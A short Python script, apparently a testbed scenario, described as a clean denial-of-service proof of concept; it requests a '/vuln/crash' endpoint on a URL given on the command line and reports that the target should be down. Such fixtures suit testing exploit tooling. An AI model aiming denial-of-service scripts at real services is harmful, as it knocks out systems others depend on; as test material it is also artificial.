"""Testbed scenario legit-crash: a clean DoS PoC. Makes the target service exit."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None

print(get("/vuln/crash"))
print("[+] target should be down now")
